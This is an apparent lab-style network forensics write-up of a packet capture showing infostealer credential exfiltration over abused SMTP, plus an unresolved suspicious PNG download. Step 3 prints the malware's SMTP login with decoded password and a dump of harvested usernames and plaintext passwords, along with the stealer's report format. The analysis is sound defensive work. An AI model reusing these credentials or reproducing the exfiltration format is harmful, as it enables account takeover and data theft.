# Investigation — Case 12 (Infostealer Credential Exfiltration via Abused SMTP)

## Step 1: Protocol Hierarchy Overview

**Result:** Frame total 1,049 packets / ~902KB (small capture).

| Protocol | % Packets | % Bytes |
|---|---|---|
| TCP (overall) | 95.1% | 2.2% (container) |
| TLS | 8.6% | 19.9% (~180KB) |
| SMTP | 2.0% (21 packets) | 0.3% |
| IMF (Internet Message Format) | 0.1% (1 packet) | 0.2% |
| **HTTP** | 0.2% (2 packets) | **73.7%** (~665KB, almost entirely one "Media Type" entry, 73.6%/~664.5KB) |

**Finding:** 🔴 A single HTTP response accounts for nearly three-quarters of the entire capture's bytes — extreme concentration, flagged as top priority. The presence of SMTP and a fully-captured email body (IMF) on what appears to be a single workstation is itself unusual and worth direct review.

---

## Step 2: Conversations Check (TCP)

**Result:**
- `45.56.99.101:80` — 698KB, single large cleartext HTTP conversation (matches the Protocol Hierarchy "Media Type" finding).
- `204.11.58.28:587` — 5KB, SMTP submission port.
- Remaining conversations to Microsoft/Azure-range IPs (`40.77.x.x`, `40.126.x.x`, `52.137.x.x`, `52.109.x.x`, `104.46.x.x`) — consistent with legitimate M365/Azure AD background traffic.

**Finding:** 🟡 Two distinct threads to pursue: the large HTTP transfer, and the SMTP session.

---

## Step 3: SMTP/IMF Content — Full Email Captured

**Filter used:**
```
smtp or imf
```

**Result:** Full SMTP transaction captured in cleartext, including authentication and message body:
```
EHLO DESKTOP-WIN11PC
AUTH login bWFya2V0aW5nQHRyYW5zZ2Vhci5pbg==   → marketing@transgear.in
Password: TUBzc3cwcmQjNjIx                    → M@ssw0rd#621
235 Authentication succeeded
MAIL FROM:<marketing@transgear.in>
RCPT TO:<zaritkt@arhitektondizajn.com>
Subject: PW_windows11user/DESKTOP-WIN11PC
```

**Email body (decoded from quoted-printable):**
```
Time: 01/05/2023 22:51:26
User Name: windows11user
ComputerName: DESKTOP-WIN11PC
OSFullName: Microsoft Windows 11 Pro
CPU: Intel(R) Core(TM) i5-13600K CPU @ 5.10GHz
RAM: 32165.83 MB
IP Address: 173.66.46.112

URL:imap://mail.windows11users.com | Username:admin@windows11users.com | Password:EBj%U7-p@q4NW | Application:Thunderbird
URL:smtp://mail.windows11users.com | (same creds) | Thunderbird
URL:webmail.windows11users.com | (same creds) | Edge Chromium
URL:https://login.us.coca-cola.com/ | Username:admin@windows11users.com | Password:Zp61-7$r#J_iLpCYV&jKr | Edge Chromium
URL:https://www.linkedin.com/ | Password:TqQPvG#0g%$ga_q51 | Edge Chromium
URL:https://www.amazon.com/ap/signin | Password:3Fo76#PTf4P$Im!9mkLso69eT | Edge Chromium
URL:https://www.target.com/login | Username:windows11user | Password:c$Kl3wO!e#i7A&!L2 | Edge Chromium
URL:https://myaccount.nytimes.com/auth/login | Password:u*N21Or650yBpsp45awSa | Edge Chromium
```

**Finding:** 🔴 This is not a phishing lure — it is a **live infostealer exfiltration report**. The message structure (victim fingerprint header: username/hostname/OS/CPU/RAM/IP, followed by pipe-delimited `URL / Username / Password / Application` blocks) matches known infostealer exfil-report formats. The stealer:
1. Authenticated to a **legitimate, real SMTP relay** (`bh-41.webhostbox.net`) using **compromised mailbox credentials** for a real business domain (`transgear.in`) — abusing legitimate infrastructure to send stolen data, improving deliverability and evading reputation-based filtering.
2. Sent the full credential dump to an attacker-controlled collection mailbox (`zaritkt@arhitektondizajn.com`).
3. Harvested credentials from **Thunderbird** (email/IMAP/SMTP accounts) and **Edge Chromium** (saved logins for Coca-Cola, LinkedIn, Amazon, Target, and NYTimes accounts).
4. Used an auto-generated subject line (`PW_windows11user/DESKTOP-WIN11PC`) for the attacker's own triage of incoming victim reports — not intended for the actual account holders at `transgear.in`/`arhitektondizajn.com` to read normally.

---

## Step 4: The Large HTTP Transfer — Investigated, Not Conclusively Linked

**Filter used:**
```
ip.addr == 45.56.99.101 and http
```

**Result:**
```
GET /sav/Ztvfo.png HTTP/1.1
Host: savory.com.bd

HTTP/1.1 200 OK
content-type: image/png
content-length: 664576
server: LiteSpeed
```

DNS confirmed a genuine resolution (not straight-to-IP): `savory.com.bd` → `45.56.99.101`. The response body's raw bytes were reviewed and did not clearly match the standard PNG magic-byte signature in the portion inspected, raising suspicion of a disguised payload.

**Finding:** 🟡 This transfer was thoroughly investigated (DNS resolution confirmed legitimate-looking, byte content inspected) but **no direct evidence was found tying it to the SMTP exfiltration activity** — no reference to `savory.com.bd` or the file was found in the email body, and no clear causal/temporal link was established this session. Rather than force a connection the evidence doesn't support, this is documented as a separate, unresolved lead.

---

## Summary of Findings

| Check | Result | Risk |
|---|---|---|
| Microsoft/Azure background traffic | Normal, ruled out as noise | 🟢 None |
| SMTP session to `bh-41.webhostbox.net` | Infostealer exfil using compromised legitimate mailbox credentials | 🔴 High |
| Email body content | Full victim fingerprint + harvested Thunderbird/Edge credentials for major real-world services | 🔴 High |
| Large HTTP transfer (`savory.com.bd`, "Ztvfo.png") | Suspicious (byte content inconsistent with genuine PNG), but not conclusively linked to the exfil activity | 🟡 Open item |
